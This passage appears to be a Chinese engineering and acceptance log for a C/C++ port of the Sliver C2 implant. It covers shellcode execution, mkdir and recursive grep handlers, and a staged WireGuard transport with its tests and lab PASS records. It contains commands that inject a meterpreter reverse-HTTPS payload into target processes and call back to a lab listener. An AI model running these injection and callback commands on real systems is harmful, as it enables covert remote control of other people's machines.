- 单测 `tests/unit/test_local_shellcode.c`（ret 成功、ud2 失败）；WSL gate-ON ctest 19 项 / 18 通过（旧 `config_self_check`）；MinGW/MSVC gate-ON/OFF 构建通过。

### 57.6 最终验收记录（2026-12-19 12:22，双平台 **PASS**）

- **Windows `INTEGRAL_STRAP`（@8da913e4）**：
  `execute-shellcode shellcode-ret.bin` → `Executed shellcode on target`；`-r` 同；`execute-shellcode --pid 4292 w64_notepad.bin` → 成功；
  `msf --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444` → `[!] Failed to inject payload:`（空，成功）；
  `msf-inject --pid 5048 --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444` 执行两次 → 控制台 `[!] Failed to inject payload:`（空，成功），**第二次 VM 弹出新 notepad 窗口**（目标进程里执行了 shellcode，可见效果）。
- **Linux `CHILLY_READ`（@8da913e4）**：
  `execute-shellcode shellcode-linux-x64-writefile.bin` → 成功，`/tmp/sliver_task_ok`=`ok`；
  `execute-shellcode --pid 1 shellcode-ret.bin` → `Executed shellcode on target`（no-op，`/tmp/sliver_task_ok` 仍为 `ok`）；
  `msf-inject --pid 1 --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444` → `[!] Failed to inject payload:`（空，no-op 成功）；
  `msf --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444` → 同（成功）。
- 结论：`execute-shellcode` / `msf` / `msf-inject` 双平台**验收 PASS**；`104 §57` 整节收口；`97 #104`、`114` 同步更新。

---

## 58. `mkdir` 父目录 + `grep` 递归/正则/上下文（2026-12-19，待验收）

### 58.1 改了什么（子模块 `8552d14`）

| 项 | 之前 | 现在 |
|---|---|---|
| `mkdir a/b/c`（父目录不存在） | `114` 记"不建父目录"——实际 handler 早已调用 `sliver_fs_mkdirs`（`src/core/fileio.c`）；缺的是测试与验收 | 已确认语义同 Go `os.MkdirAll`：逐级建目录、已存在目录算成功、已存在**文件**报错；`test_platform` 新增 5 条 `mkdirs` 断言（WSL 通过） |
| `grep -r <目录>` | 报 `grep: path is a directory (recursive search is not supported)`；Windows 曾报 `grep: cannot read path` | 目录遍历（`Recursive` 决定是否进子目录，跳过符号链接目录，深度上限 16）；支持 `目录/glob`（`filter`）；每文件一组结果写入 `Grep.Results` map（多文件编码 `sliver_grep_encode_files`） |
| `grep -i` / `grep -e` | C 侧是 `strstr` 子串匹配，client 发来的 `(?i)hello`、`(^|\s)hello(\s|$)` 被当字面量 | 新增自包含 Go-regexp 子集引擎 `src/core/regex.c`（`include/sliver/regex.h`）：`(?i)/(?m)/(?s)` 前缀与 `(?i:...)`、分组 `()`、分支 `|`、`* + ? {m,n}`、字符类 `[...]`/`[^...]`、`\d \D \s \S \w \W \b \B`、`^ $ .`、转义；每行**全部**匹配位置（`GrepLinePosition` 多条） |
| 上下文 `-A/-B/-C` | 旧实现 `-A 1/-B 1` 在 Windows 上无上下文块（`-A 3` 有） | 重写：before 用 3 行环形缓冲（含匹配行之前的行，排除匹配行本身），after 用 pending 队列（匹配行之后的 N 行，含后续匹配行，同 Go）；上限 3 行（与 client 的 `-A/-B/-C` 实际值对应） |
| 无效正则 | 按字面匹配 | `Response.Err` = `There was a problem with the supplied search pattern: <原因>`（Go 文案） |
| 二进制/非 UTF-8 | 当普通文本 | 行不是合法 UTF-8 → `IsBinary=true`；该行只回 `LineNumber`（无 Line/Positions，同 Go） |

测试：`tests/unit/test_grep.c`（ctest `grep_rpc`，9 组：子串、`(?i)`、上下文、`-e` 形态、目录非递归、目录递归、无效正则、无命中、字符类+分支）；
`tests/unit/test_platform.c` 的 `mkdirs` 断言。WSL gate-ON ctest **20 项 19 通过**（只有旧的 `config_self_check` 失败）；MinGW/MSVC gate-ON/OFF 构建通过。

### 58.2 验收准备（一次性）

- 用新子模块 `8552d14` 重新 `generate-cpp`（Windows mingw + Linux zig 各一次），VM 上运行，`use` 会话；server 不用重编。
- 目标机测试文件（操作者本机先建好，再 `upload` 上去）：

`a.txt`（5 行，第 2 行是 HELLO、第 4 行是 hello）：
```text
line1 alpha
line2 HELLO world
line3 beta
line4 hello
line5 gamma
```

`b.txt`（3 行）：
```text
top
hello sub
end
```

- Linux 目标（Kali）：`mkdir /tmp/grepdemo`；`mkdir /tmp/grepdemo/sub`；`upload a.txt /tmp/grepdemo/a.txt`；`upload b.txt /tmp/grepdemo/sub/b.txt`
- Windows 目标：`mkdir C:\Users\Dokey\Desktop\grepdemo`；`mkdir C:\Users\Dokey\Desktop\grepdemo\sub`；`upload a.txt C:\Users\Dokey\Desktop\grepdemo\a.txt`；`upload b.txt C:\Users\Dokey\Desktop\grepdemo\sub\b.txt`

### 58.3 验收步骤（每条一行命令；Windows/Linux 同样跑，路径换成对应系统的）

**S1 `mkdir` 父目录链**
```text
mkdir <DEMO>/deep/level1/level2
ls <DEMO>/deep/level1
mkdir <DEMO>/deep/level1/level2
mkdir <DEMO>/a.txt
```
期望：
1. 第一条成功（`PrintMkdir` 只打印路径），`ls` 能看到 `level2`；
2. 再 `mkdir` 同一路径仍然成功（已存在目录 = 成功）；
3. `mkdir <DEMO>/a.txt`（已存在的**文件**）→ 报错（`mkdir ...: ...`），不能显示成功。
（Linux 的 `<DEMO>` = `/tmp/grepdemo`；Windows 的 `<DEMO>` = `C:\Users\Dokey\Desktop\grepdemo`）

**S2 `grep` 单文件 + 上下文**
```text
grep hello <DEMO>/a.txt
grep hello <DEMO>/a.txt -A 1 -B 1
```
期望：
- 第一条：`Found 1 matching line for hello in <DEMO>/a.txt`，下面 `a.txt: Line 4: hello`（匹配文字高亮为粗红）；
- 第二条：`Found 1 matching line ...`，显示 `a.txt (match on line 4)` + 上下文块（前 1 行 `line3 beta`、匹配行 `line4 hello`、后 1 行 `line5 gamma`）。

**S3 `-i`（大小写不敏感）与 `-e`（整词）**
```text
grep hello <DEMO>/a.txt -i
grep hello <DEMO>/a.txt -e
```
期望：
- `-i`：`Found 2 matching lines`，命中 `Line 2: HELLO world` 和 `Line 4: hello`（client 把 `-i` 变成 `(?i)` 前缀，植入体按 Go 正则解释）；
- `-e`：`Found 1 matching line`，只命中第 4 行（client 发 `(^|\s)hello(\s|$)`）。

**S4 `grep -r` 目录（递归 vs 非递归）**
```text
grep hello <DEMO> -r
grep hello <DEMO>
```
期望：
- 带 `-r`：`Found 2 matching lines`，包含 `a.txt` 第 4 行和 `sub/b.txt` 第 2 行（两个文件路径都出现）；
- 不带 `-r`：`Found 1 matching line`，只有 `a.txt` 第 4 行（不进 `sub/`）。

**S5 无命中 / 无效正则**
```text
grep zzz_absent <DEMO>/a.txt
grep "(" <DEMO>/a.txt
```
期望：
- `Found 0 matching lines`（无错误）；
- `There was a problem with the supplied search pattern: ...`（`Response.Err`，不是 0 命中）。

### 58.4 判据

- S1 三条全符合；S2 两条输出与上下文块符合；S3 命中行数 2 / 1；S4 命中行数 2（含 `sub/b.txt`）/ 1；S5 分别为 0 命中与错误文案。
- 任何一条不符，把控制台输出贴回来（含 `grep ...` 整行与 `Found N` 行）。

### 58.5 验收进度（2026-12-19 13:36，Windows `SOPHISTICATED_RACCOON` @8552d14f / Linux `EUROPEAN_FACULTY` @8552d14f）

| 步骤 | Windows | Linux |
|---|---|---|
| S1 `mkdir <DEMO>/deep/level1/level2` | **PASS**：成功并打印路径；`ls level1` 见 `level2`；重复 `mkdir` 成功 | **PASS**：`/tmp/grepdemo/deep/level1/level2` 成功，`ls` 见 `level2`；重复 `mkdir` 成功 |
| S1 `mkdir <DEMO>/a.txt`（已存在**文件**） | 路径打错成 `gredemo/a.txt`（不是 `grepdemo`）→ 新建了一个目录，不构成测试；**待补跑** | **PASS**：`mkdir /tmp/grepdemo/a.txt: File exists` |
| S2 `grep hello a.txt` | **PASS**：`Found 1 matching line`，`Line 4: line4 hello` | **PASS** |
| S2 `-A 1 -B 1` | **PASS**：`(match on line 4)` + `line3 beta` / `line4 hello` / `line5 gamma` | **PASS**（同上） |
| S3 `-i` | **PASS**：`Found 2 matching lines`（Line 2 `HELLO` + Line 4 `hello`） | **PASS** |
| S3 `-e` | **PASS**：`Found 1 matching line`（Line 4） | **PASS** |
| S4 `-r <DEMO>` | **PASS**：`Found 2 matching lines`（`a.txt` L4 + `sub/b.txt` L2） | **PASS**：`/tmp/grepdemo/sub/b.txt: Line 2` + `/tmp/grepdemo/a.txt: Line 4` |
| S4 不带 `-r` | **PASS**：`Found 1 matching line`（仅 `a.txt`） | **PASS** |
| S5 无命中 `zzz_absent` | **PASS**：`Found 0 matching lines` | **PASS** |
| S5 无效正则 `grep "("` | **client 侧拦截**：`[!] ( is not a valid regex: error parsing regexp: missing closing ): `(``（官方 console 在发 RPC 前就 `regexp.Compile`，请求未到植入体） | 同左 |

**说明（不是缺陷）**

- Windows 的 `grep hello C:/Users/dokey/Desktop/gredemo/a.txt` 返回 `Found 0 matching lines`：上一行 `mkdir …gredemo/a.txt` 把 `gredemo/a.txt` 建成了**空目录**，对空目录非递归搜索 = 0 个文件 → 0 命中，符合语义（`gredemo` 是笔误，非 `grepdemo`）。
- `grep "("` 在 console 里永远先被 client 的 `regexp.Compile` 拦下（官方行为）；植入体的无效正则文案（`There was a problem with the supplied search pattern: …`）由 `grep_rpc` 单测覆盖（已通过）。
- Linux `mkdir /tem/grepdemo/deep/level1/level2`（笔误 `/tem`）：kali 非 root 无法在 `/` 下建 `tem`，所以失败是正确行为；旧代码忽略中间失败导致文案是误导性的 `No such file or directory`。已在子模块 `7d38aea` 修正：`sliver_fs_mkdirs` 在第一个创建失败的组件上停止并保留其错误（现在应为 `…: Permission denied`）；同时 POSIX 只按 `/` 分层（`\` 是文件名合法字符），Windows 跳过 `C:` /  UNC server 前缀。
- Linux `ls /tmp/grepdemo/level1` 显示 `/tmp/grepdemo (0 items)`：该路径不存在（正确路径是 `deep/level1`），非缺陷。

**剩余需补跑（重新 generate-cpp 到 `7d38aea` 后）**

1. Windows：`mkdir C:/Users/Dokey/Desktop/grepdemo/a.txt`（`a.txt` 是已存在文件）→ 期望报错（`mkdir …: File exists` 类文案），不显示成功；再 `ls C:/Users/Dokey/Desktop/grepdemo` 确认 `a.txt` 还是文件。
2. （可选）Linux：`mkdir /tem/grepdemo/deep/level1/level2` → 现在应报 `Permission denied`（而不是 `No such file or directory`）。

其余 S2–S5 双平台**均 PASS**；补完这两条后 `104 §58` 整节收口。

### 58.6 最终验收记录（2026-12-19 13:49，双平台 **PASS**）

- **Windows `WONDERFUL_AGENT` @7d38aea8**：`mkdir C:/Users/Dokey/Desktop/grepdemo/a.txt`（已存在文件）→
  `[!] rpc error: code = FailedPrecondition desc = mkdir C:/Users/Dokey/Desktop/grepdemo/a.txt: 当文件已存在时，无法创建该文件。`
  （本地化 Win32 文案，即 ERROR_ALREADY_EXISTS 对应错误；未显示成功）。
- **Linux `NUCLEAR_ALPHABET` @7d38aea8**：`mkdir /tem/grepdemo/deep/level1/level2` → `…: Permission denied`（第一个失败组件的错误，`7d38aea` 修正）；
  `grep "("` → `[!] ( is not a valid regex: error parsing regexp: missing closing ): \`(\``（client 侧校验，同官方）。
- 结合 `58.5`：S1（mkdir 父目录链、重复 mkdir、已存在文件报错）、S2（文件 grep+上下文）、S3（`-i`/`-e`）、S4（`-r` 递归/非递归）、S5（无命中；无效正则 client 拦截）**双平台全部 PASS**。

---

## 59. WireGuard 传输 阶段 A：配置管线 + key-exchange 解析（2026-12-19，待验收）

### 59.1 交付（子模块 `f6182dc` + `server/cppbuild/config.go`）

| 项 | 内容 |
|---|---|
| 配置管线 | `server/cppbuild/config.go` 的 config.json 增 `wg_key_exchange_port` / `wg_tcp_comms_port`（来自 `ImplantConfig.WGKeyExchangePort` / `WGTcpCommsPort`，`generate` 的 `--key-exchange` / `--tcp-comms`，默认 1337 / 8888）；`cmake/SliverConfigGen.cmake` 生成 `#define SLIVER_WG_KEY_EXCHANGE_PORT` / `SLIVER_WG_TCP_COMMS_PORT`（字段缺失或 0 → Go 默认 1337 / 8888）；`sliver/config.h` 新 accessor `sliver_config_wg_key_exchange_port()` / `sliver_config_wg_tcp_comms_port()` |
| key-exchange 解析 | `sliver_wg_parse_key_exchange()`（`include/sliver/channel.h` + `src/transport/channel_wg.c`）：解析服务端回写的 `"<植入体私钥hex64>|<服务端公钥hex64>|<隧道IPv4>"`，与 Go `doKeyExchange` 同校验（≤256 字节、`|` 恰 3 段、每把 key 恰 64 hex、IPv4 点分四段 0-255 且无前导零）；成功回填三段并 NUL 结尾，失败给可读原因 |
| 单测 | `tests/unit/test_wg.c`（ctest `wg_bootstrap`）12 条断言：valid、2 段、4 段、key 63 字符、非 hex、IP 256、IP 三段、IP 前导零、>256 字节、大写 hex、默认端口 1337、8888 |
| 设计文档 | `docs/refactor/118-wireguard-transport-design.md`：协议事实 + A/B/C/D 分阶段（B = Noise_IK + UDP，C = 极简 IPv4/TCP 客户端 + `MUX/1`/yamux/签名字帧上线，D = wg RPC handlers + 控制台验收） |

**重要事实**（阶段划分据此）：key exchange 的 TCP 连接跑在**粗隧道里**（用构建期静态 WG keys 建的隧道），所以阶段 A 只做"能单测的纯函数/配置"；真正的 bootstrap 端到端要等 B（Noise+UDP）和 C（用户态 TCP）完成。

### 59.2 验收步骤（完整操作；均在 `D:\GOPATH\src\C2\sliver` 下）

**Step 1（必做）· Windows 单元测试（已编好的可执行文件）**

```powershell
cd D:\GOPATH\src\C2\sliver
.\implant-cpp\build\mingw\bin\test_wg.exe
```

期望（12 行 `ok` + 结尾 `wg stage A checks passed`，退出码 0）：

```text
ok   valid response parsed (priv, pub, tun ip)
ok   two fields rejected
ok   four fields rejected
ok   63-char key rejected
ok   non-hex key rejected
ok   octet 256 rejected
ok   three-part IPv4 rejected
ok   leading-zero octet rejected
ok   >256 bytes rejected
ok   uppercase hex accepted
ok   default WG key-exchange port = 1337
ok   default WG TCP comms port = 8888
wg stage A checks passed
```

**Step 2（必做）· WSL ctest 同一用例（CI 版）**

```powershell
wsl -d Ubuntu -- bash -lc "cd /tmp/wasm-c && ctest -R wg_bootstrap -V"
```

期望：12 条 `ok` + `1/1 Test #… wg_bootstrap … Passed`；整套 `ctest` 为 **21 项 20 通过**（唯一失败是旧的 `config_self_check`，与本条无关）。
若 `/tmp/wasm-c` 不存在，先配置构建：

```powershell
wsl -d Ubuntu -- bash -lc "cmake -G Ninja -S /mnt/d/GOPATH/src/C2/sliver/implant-cpp -B /tmp/wasm-c -DCMAKE_BUILD_TYPE=Release -DBUILD_TESTING=ON -DSLIVER_ENABLE_WASM_EXT=ON && cmake --build /tmp/wasm-c -j8"
```

**Step 3（必做）· 重新编 server（Go 侧改了 `server/cppbuild/config.go`，旧 `sliver-server-wasm2.exe` 不含新字段）**

```powershell
cd D:\GOPATH\src\C2\sliver
$env:CGO_ENABLED = '0'
D:\Go\bin\go.exe build -mod=vendor -trimpath -tags "go_sqlite,server" -o D:\GOPATH\src\C2\sliver\sliver-server-wga.exe .\server
```

停下旧 server，用 `D:\GOPATH\src\C2\sliver\sliver-server-wga.exe` 启动（沿用原 `~/.sliver` 配置）。

**Step 4（必做）· generate-cpp + 查 config.json（配置管线）**

在 server console 里生成一个普通 mtls 镜像（不需要 WG）：

```text
generate-cpp --mtls 192.168.109.1 --os windows --arch amd64 --format exe --toolchain mingw --save D:/GOPATH/src/C2/sliver/output/
```

记下输出的 NAME（例如 `SOMETHING_…`），在另一个 PowerShell 里执行：

```powershell
$name = "<NAME>"
$cfg = "$env:USERPROFILE\.sliver\slivers\windows\amd64\$name\config.json"
$j = Get-Content $cfg -Raw | ConvertFrom-Json
"wg_implant_priv_key=$($j.wg_implant_priv_key.Length) wg_server_pub_key=$($j.wg_server_pub_key.Length) wg_peer_tun_ip=$($j.wg_peer_tun_ip.Length)"
"wg_key_exchange_port=$($j.wg_key_exchange_port) wg_tcp_comms_port=$($j.wg_tcp_comms_port)"
```

期望：
- 第 1 行三个既有字段长度均 > 0（这条是旧的 WG secrets，早已在）；
- 第 2 行：`wg_key_exchange_port=1337 wg_tcp_comms_port=8888`（`generate-cpp` 的 `--key-exchange` / `--tcp-comms` 默认值，`client/command/generate` 的 `DefaultWGKeyExPort`=1337、`DefaultWGNPort`=8888；本轮新增的就是这两个字段）。

（可选）验证覆盖值：`generate-cpp … --key-exchange 1444 --tcp-comms 9999 …` 再查上面文件，期望 `wg_key_exchange_port=1444 wg_tcp_comms_port=9999`。

**Step 5（推荐）· 回归：新镜像照常上线**

把 `D:/GOPATH/src/C2/sliver/output/<NAME>.exe` 在 Windows VM 上运行 → console 出现 session → `use <ID>` → `ping` → 期望 `Pong <nonce>`（`generate-cpp` 常规 mtls 路径不受影响）。
阶段 A 到此结束；C 植入体此时**仍不能**用 `wg://` 上线（`channel_wg.c` 的 dial 还是占位，阶段 B 做 Noise+UDP、C 做用户态 TCP）。

### 59.3 判据

- 59.2 第 1 条全过；第 2 条通过；第 3 条（若跑）字段与默认值对；第 4 条不回归。
- 阶段 B 预告：Noise_IK 发起方 + UDP（mbedTLS 原语），用 WSL 里的 `wireguard-go` Go 桩做握手/回传对拍。

### 59.4 验收记录（2026-12-19 14:33，**PASS**）

- Windows `implant-cpp\build\mingw\bin\test_wg.exe`：12 行 `ok` + `wg stage A checks passed`（退出码 0）→ Step 1 PASS。
- WSL `ctest -R wg_bootstrap -V`：`1/1 Test #3: wg_bootstrap … Passed`、12 条 ok → Step 2 PASS；随后重配 `/tmp/wasm-c` 并全量重建成功（仅告警）。
- server 重建（`sliver-server-wga.exe`）后 `generate-cpp --mtls … --toolchain mingw`：config.json `wg_key_exchange_port=1337 wg_tcp_comms_port=8888` → Step 4 新字段 PASS（`wg_implant_priv_key=0 wg_server_pub_key=0 wg_peer_tun_ip=0` 因本次为纯 mtls 生成、未带 WG，属预期）。
- 生成的 `FUNCTIONAL_DISH.exe`（@f6182dc0，761 KiB）在 Windows VM 上线：session `4102f0bf`，`use` 后 `ping` → `Ping 480424` / `Pong 480424` → Step 5 回归 PASS。
- 判据：`104 §59.3` 全部满足 → **阶段 A 验收 PASS**。下一步阶段 B（Noise_IK + UDP + wireguard-go 桩对拍）。

---

## 60. WireGuard 传输 阶段 B：Noise_IK 发起方 + 传输加密（2026-12-19，待验收）

### 60.1 交付（子模块 `190ad07`）

| 文件 | 内容 |
|---|---|
| `include/sliver/blake2s.h`、`src/crypto/blake2s.c` | BLAKE2s-256（RFC 7693，单次调用 + 可选 key，输出长度可变）；vendored mbedTLS 没有 BLAKE2s |
| `include/sliver/wg_noise.h`、`src/transport/wg_noise.c` | WireGuard Noise_IK **发起方**，对照 `vendor/golang.zx2c4.com/wireguard/device/noise-protocol.go`：`session_init`（clamp 静态私钥 / 推导公钥 / 预计算 static-static DH）；`handshake_initiate`（148 字节 type1：ephemeral、加密静态公钥、加密 TAI64N 时间戳、BLAKE2s transcript、HMAC-BLAKE2s KDF1/2/3、keyed BLAKE2s-128 MAC1）；`handshake_consume_response`（92 字节 type2：校验空 AEAD 块 → KDF2(chain,nil) 得 `send_key`/`recv_key`）；`transport_seal/open`（type4：16 字节头 type/receiver/counter + 16 字节对齐零填充 + ChaCha20-Poly1305，nonce=0∥counter LE；支持空 keepalive） |
| `tests/unit/test_wg_noise.c`（ctest `wg_noise`） | 17 条已知答案断言（向量由 Go 参考程序用 Go 自己的 x/crypto `blake2s`/`chacha20poly1305`/`curve25519` 按 wireguard-go 的 `noise-protocol.go` 同步骤生成）：BLAKE2s("abc"/"")、InitialChainKey/InitialHash、X25519 公钥、initiation 148 字节逐字节（含 MAC1）、consume 后的 send/recv key、counter=0 的发送密文、counter=1 的 keepalive 密文、Go responder→initiator 包解密、篡改响应被拒且状态保持 initiation-created、未发起即消费被拒 |

实现沿用现有密码封装：`sliver_chachapoly_seal/open`、`sliver_x25519_shared`（mbedTLS PSA）、`sliver_random_bytes`。
`wg_noise.c` 只做 crypto/Noise，**没有 UDP socket、没有 IP/TCP 栈**（那是阶段 C）。

### 60.2 验收步骤（不需要 server 重编、不需要 VM）

**Step 1（必做）· Windows 测试程序**

```powershell
cd D:\GOPATH\src\C2\sliver
.\implant-cpp\build\mingw\bin\test_wg_noise.exe
```

期望：17 行 `ok` + 最后一行 `wg noise checks passed`（退出码 0）：

```text
ok   blake2s-256("abc") matches the Go vector
ok   blake2s-256("") matches the Go vector
ok   InitialChainKey matches
ok   InitialHash matches
ok   X25519 public key of the static private key matches
ok   session init
ok   handshake initiation matches the Go vector (148 bytes)
ok   consume response
ok   initiator send_key matches the Go derivation
ok   initiator recv_key matches the Go derivation
ok   remote index taken from the response sender
ok   transport packet (counter 0) matches the Go ciphertext
ok   keepalive packet (counter 1) matches the Go ciphertext
ok   responder -> initiator transport packet decrypts to the expected plaintext
ok   tampered response is rejected
ok   state stays initiation-created after a rejected response
ok   response before initiation is rejected
wg noise checks passed
```

**Step 2（必做）· WSL ctest**

```powershell
wsl -d Ubuntu -- bash -lc "cd /tmp/wasm-c && ctest -R wg_noise -V"
```

期望：`1/1 Test #… wg_noise … Passed`（17 条 ok）；整套 `ctest` **22 项 21 通过**（唯一失败仍是旧的 `config_self_check`）。
（`/tmp/wasm-c` 若不在，按 `104 §59.2` Step 2 的配置命令重建后再跑。）

**Step 3（可选）· 回归**

普通 mtls `generate-cpp` 镜像照常构建/上线（阶段 B 只改了 crypto/transport 源文件并加了一个开关无关的新测试；`sliver_config_feature_wg` 等不变，server 无改动）。如需完整回归：`generate-cpp --mtls …` → VM 运行 → `use` → `ping` → `Pong`。

### 60.3 判据

- Step 1 与 Step 2 全过（17 条 + Passed）；Step 3 不回归。
- 阶段 B 的边界：真机 wg 会话**仍需**阶段 C（UDP socket + IPv4/TCP 客户端 + `"MUX/1"`/yamux 帧管道），届时才能 `wg://` 上线并验收 `wg-*`。

### 60.4 验收记录（2026-12-19，**PASS**）

- Windows `implant-cpp\build\mingw\bin\test_wg_noise.exe`：17 行 `ok` + `wg noise checks passed`（退出码 0）→ Step 1 PASS。
- WSL `ctest -R wg_noise -V`：`1/1 Test #9: wg_noise … Passed`（17 条 ok，`wg noise checks passed`）→ Step 2 PASS。
- 判据：`104 §60.3` 满足 → **阶段 B 验收 PASS**。下一步阶段 C（UDP socket + 极简 IPv4/TCP 客户端 + `MUX/1`/yamux/签名字帧，让 wg 会话上线）。

---

## 61. WireGuard 传输 阶段 C（第 1 部分）：UDP 设备 + 握手/传输收发（2026-12-19，待验收）

### 61.1 交付（子模块 `c68807f`）

| 文件 | 内容 |
|---|---|
| `include/sliver/wg_device.h`、`src/transport/wg_device.c` | WireGuard 设备（UDP）：`sliver_udp_open` 连接对端；从 64 hex 字符构建会话；`handshake`（initiation → 等 response → 消费得传输密钥，重试 `tries` 次）；`send/poll`（type4 传输包封/解，解出的 IPv4 包交上层）；keepalive（空传输包）；`sliver_plat_init()` 于测试中在 Windows 上做 WSAStartup |
| `tests/wgstub/main.go` | Go responder 桩（x/crypto blake2s/chacha20poly1305/curve25519，照 wireguard-go `noise-protocol.go`）：收到 initiation 回 response 并派生密钥；收到传输包解密、用自己密钥/counter 回显明文（含空 keepalive 回显） |
| `tests/unit/test_wg_device.c`（ctest `wg_device`） | 无参数时打印 `SKIP`（ctest 路径，退出 0）；带端口参数时实测：UDP 握手、发 16 字节包、等回显、keepalive 发/回显 |
| `tests/wgstub/run_wg_device_test.sh` | 起桩（预编译的 linux/amd64 二进制 `implant-cpp/build/tmp/wgstub_linux`）+ 跑测试 |

验证（本轮已跑）：WSL 实时 UDP 回环 **5/5 ok**（`device open` / `UDP handshake` / `transport send` / `echoed` / `keepalive echoed`）；
Windows 本机回环同样 **5/5 ok**；WSL ctest 23 项 22 通过（旧 `config_self_check` 除外）；MinGW/MSVC gate ON/OFF 构建通过。

### 61.2 验收步骤

**Step 1（必做）· Windows 回环（两个 PowerShell 窗口）**

窗口 A（桩）：
```powershell
cd D:\GOPATH\src\C2\sliver
.\implant-cpp\build\mingw\bin\wgstub.exe -listen 127.0.0.1:45678
```
期望：`STUB responder static pubkey: 392d174a…` + `STUB listening on 127.0.0.1:45678`。

窗口 B（测试）：
```powershell
.\implant-cpp\build\mingw\bin\test_wg_device.exe 45678
```
期望（5 行 ok + 结尾）：
```text
ok   device open (UDP socket + Noise session)
ok   UDP handshake: initiation -> response consumed
ok   transport send (16 bytes)
ok   stub echoed the transport plaintext back
ok   keepalive (empty transport packet) echoed back
wg device checks passed
```
窗口 A 应同时看到：`STUB handshake response sent (initiator index …)`、`STUB transport rx 16 bytes (counter 0)`、`STUB transport rx 0 bytes (counter 1)`。

（若 `wgstub.exe` 不存在，用本机 Go 重编：`$env:GOOS='windows'; $env:GOARCH='amd64'; $env:CGO_ENABLED='0'; D:\Go\bin\go.exe build -mod=vendor -o implant-cpp\build\mingw\bin\wgstub.exe ./implant-cpp/tests/wgstub`。）

**Step 2（必做）· WSL 一键实时 UDP 测试**

```powershell
wsl -d Ubuntu -- /bin/bash /mnt/d/GOPATH/src/C2/sliver/implant-cpp/tests/wgstub/run_wg_device_test.sh /tmp/wasm-c 45678
```
期望末尾 `wg device checks passed` 与 `--- stub log ---` 里的 echo 记录。
（脚本使用 `implant-cpp/build/tmp/wgstub_linux`，不在时用 Windows Go 交叉编译：`$env:GOOS='linux'; $env:GOARCH='amd64'; $env:CGO_ENABLED='0'; D:\Go\bin\go.exe build -mod=vendor -o implant-cpp\build\tmp\wgstub_linux ./implant-cpp/tests/wgstub`。）

**Step 3（可选）· ctest**：`wsl -d Ubuntu -- bash -lc "cd /tmp/wasm-c && ctest"` → 23 项 22 通过（`config_self_check` 旧失败不计；`wg_device` 无参数打印 SKIP）。

### 61.3 判据与边界

- Step 1/2 全过（5/5 + `wg device checks passed`）；Step 3 不回归。
- 边界：阶段 C 第 1 部分只做**数据报 + Noise 握手/传输**。下面才是第 2 部分：极简 IPv4+TCP 客户端栈（SYN/SYN-ACK/ACK、seq/ack、重传/窗口、RST/FIN）+ `"MUX/1"`/yamux/签名字帧 + key-exchange bootstrap + `wg://` 上线（`sessions` 里 `Transport=wg`）。

### 61.4 验收记录（2026-12-19，**PASS**）

- Step 1 Windows 回环：窗口 A（`wgstub.exe -listen 127.0.0.1:45678`）打印 `STUB handshake response sent (initiator index 784291987)`、`STUB transport rx 16 bytes (counter 0): 534c495645522d57472d554450212121`、`STUB transport rx 0 bytes (counter 1)`；窗口 B `test_wg_device.exe 45678` 5 行 `ok` + `wg device checks passed` → PASS。
- Step 2 WSL 实时 UDP：`run_wg_device_test.sh /tmp/wasm-c 45678` 5 行 `ok` + `wg device checks passed`，stub 日志同上（initiator index 2001829043）→ PASS。
- Step 3 ctest：23 项 22 通过，唯一失败为旧的 `config_self_check`（与本条无关）；`wg_bootstrap` / `wg_noise` / `wg_device` 均 Passed → PASS。
- 结论：**阶段 C-1 验收 PASS**。下一步 C-2（极简 IPv4/TCP 客户端栈 + key-exchange bootstrap + `MUX/1`/yamux/签名字帧 + `wg://` 上线）。

---

## 62. WireGuard 传输 阶段 C-2：IPv4/TCP 客户端 + key-exchange bootstrap + `wg://` 上线（2026-12-19，待验收）

### 62.1 交付（子模块 `b331d64`）

| 文件 | 内容 |
|---|---|
| `include/sliver/wg_tcp.h`、`src/transport/wg_tcp.c` | 极简 IPv4+TCP **客户端**：带 MSS 选项的 SYN → SYN-ACK → ACK；双向按序数据、累积 ACK、IPv4/TCP 校验和；64 KiB 接收缓冲；256 KiB 发送缓冲 + go-back-N 重传（300 ms）；乱序丢弃 + 重复 ACK；FIN/RST；`sliver_wg_parse_ipv4` |
| `channel_mtls.c` + `channel.h` | 抽出共享的 `sliver_channel_stream_from_transport(transport, age key, server pubkey)`（接管 transport：写 `"MUX/1"` → yamux → 签名字帧 → `sliver_channel_t` STREAM）；mtls dial 变为 transport_connect + 该 helper（行为不变） |
| `channel_wg.c` | 真实 `sliver_channel_wg_dial`：① 用构建期静态 WG keys 建设备并握手 → ② 隧道内 TCP `100.64.0.1:<keyExchangePort>` 读回 `"priv\|serverPub\|tunIP"`（`sliver_wg_parse_key_exchange`）→ ③ 用会话密钥重建并握手 → ④ 隧道内 TCP `100.64.0.1:<tcpCommsPort>` → 包成 `sliver_transport_t`（WireGuard / Noise_IK/ChaCha20-Poly1305）→ 共享 STREAM 通道。密钥来自 `SLIVER_SECRET_WG_*`，端口来自 `sliver_config_wg_key_exchange_port()` / `sliver_config_wg_tcp_comms_port()` |
| CMake | `wg_tcp.c` 进核心库；`channel.h` 引 `transport.h`（共享 helper 原型） |

验证（本轮已跑）：WSL gate-ON ctest **23 项 22 通过**（仅旧 `config_self_check`）；MinGW/MSVC gate ON/OFF 构建通过。**端到端上线（VM + 真实 server）尚未验收**，需按下面步骤实测。

### 62.2 验收步骤（真机 `wg://` 上线）

**准备**：server 用你当前重编的 `sliver-server-wga.exe`（含 cppbuild 的 WG 端口字段）；确认 Windows 主机 UDP 53（或你选的端口）对 VM 开放；VM 上能访问 `192.168.109.1`。

**Step 1（server console）· 起 WireGuard listener**
```text
wg
```
（默认 `udp:53, tcp-comms:8888, key-exchange:1337`，与植入体默认一致；如 53 被占用：`wg -l 51820`，后面生成时 `--wg 192.168.109.1:51820`。）
期望：`Starting Wireguard listener (udp:53, tcp-comms:8888, key-exchange:1337) ...` 与 `Successfully started job #N`。

**Step 2（server console）· 生成只走 WG 的 C 植入体**
```text
generate-cpp --wg 192.168.109.1:53 --os windows --arch amd64 --format exe --toolchain mingw --save D:/GOPATH/src/C2/sliver/output/
```
